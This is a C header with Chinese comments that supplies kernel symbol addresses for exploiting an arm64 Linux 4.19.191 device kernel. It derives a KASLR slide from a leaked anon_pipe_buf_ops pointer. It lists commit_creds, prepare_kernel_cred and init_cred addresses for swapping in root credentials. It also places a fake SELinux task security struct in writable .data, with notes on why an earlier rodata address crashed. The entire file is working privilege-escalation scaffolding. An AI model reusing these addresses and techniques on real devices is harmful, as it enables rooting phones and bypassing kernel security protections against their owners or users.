/*
 * zyb419_syms.h — 4.19.191 B 槽内核数据/文本符号（VA，slide=0 时）
 *
 * 来源：
 *   - images/kallsyms_b.txt（文本符号，KALLSYMS_ALL=n 仅 T/t）
 *   - kernel_b.bin 模式扫描（数据符号，BASE=0xffffff8008080000 校准）
 * 校验锚点：commit_creds/sock_def_readable 指令字节、anon_pipe_buf_ops
 * can_merge=1 + 4 函数指针与 kallsyms 逐一比对、init_cred usage=4/caps 全集。
 *
 * 用法：runtime = UAR_SYM_XXX + slide，slide = leaked_anon_pipe_buf_ops
 *       - UAR_SYM_ANON_PIPE_BUF_OPS。slide 必须满足 % UAR_KASLR_ALIGN==0。
 */
#ifndef ZYB419_SYMS_H
#define ZYB419_SYMS_H

/* Image 运行时基址（text_offset=0x80000，file_off = VA - BASE） */
#define UAR_IMAGE_BASE            0xffffff8008080000UL

/* KASLR：RANDOMIZE_BASE=y，PMD 粒度对齐 */
#define UAR_KASLR_ALIGN           0x200000UL
#define UAR_KASLR_MAX             0x4000000000UL  /* arm64 39-bit VA：线性映射随机化可达 ~256GB */

/* ---- 文本符号（kallsyms_b.txt） ---- */
#define UAR_SYM_COMMIT_CREDS            0xffffff80080e0404UL
#define UAR_SYM_PREPARE_KERNEL_CRED     0xffffff80080e06a4UL
#define UAR_SYM_REVERT_CREDS            0xffffff80080e0658UL

/* ---- 数据符号（镜像扫描） ---- */
/* pipe_buf_operations：can_merge@+0=1, confirm/release/steal/get 与
 * kallsyms generic_pipe_buf_confirm=...274ec8 / anon_pipe_buf_release=
 * ...2764cc / anon_pipe_buf_steal=...276550 / generic_pipe_buf_get=
 * ...274e6c 逐字段吻合。邻位 0x...280228 为 nomerge_ops(can_merge=0)。 */
#define UAR_SYM_ANON_PIPE_BUF_OPS       0xffffff8009300200UL

/* init_cred：usage=4, uid..fsgid=0, cap_permitted/effective/bset=
 * 0x3fffffffff（CAP_FULL_SET）, security=0（cred_init_security 运行时
 * kzalloc 补），user/user_ns/group_info 指向下列三符号。 */
#define UAR_SYM_INIT_CRED               0xffffff8009a38de8UL
#define UAR_SYM_ROOT_USER               0xffffff8009a37fe0UL
#define UAR_SYM_INIT_USER_NS            0xffffff8009a37df0UL
#define UAR_SYM_INIT_GROUPS             0xffffff8009a38de0UL

/* fake tsec（task_security_struct）：位于可写 .data（init_cred 附近），
 * 内容 u32[0]=8192, u32[1]=1 → skb.nf_bridge 视角 refcount use=8192→8191
 * （不归零不 kfree），cred.security 视角 sid=1(SECINITSID_KERNEL)。
 * 注意：原选的 0x...93001d4 在 rodata，nf_bridge_put 写入时触发
 * "Unable to handle kernel write to read-only memory"，故改用 .data。 */
#define UAR_SYM_FAKE_TSEC               0xffffff8009a30fa0UL

/* static_usermodehelper_path 字符串 "/system_ext/bin/aee_core_forwarder"
 * （STATIC_USERMODEHELPER=y，仅审计参考，不作利用原语） */
#define UAR_SYM_STATIC_UMH_PATH_STR     0xffffff80097109acUL

/* 由 slide 计算运行时地址；失败返回 0 */
static inline unsigned long uar_sym(unsigned long base, unsigned long slide)
{
	unsigned long v;
	if (slide >= UAR_KASLR_MAX || ~base < slide)
		return 0;
	v = base + slide;
	if ((v >> 48) != 0xffffUL)
		return 0;
	return v;
}

#endif /* ZYB419_SYMS_H */
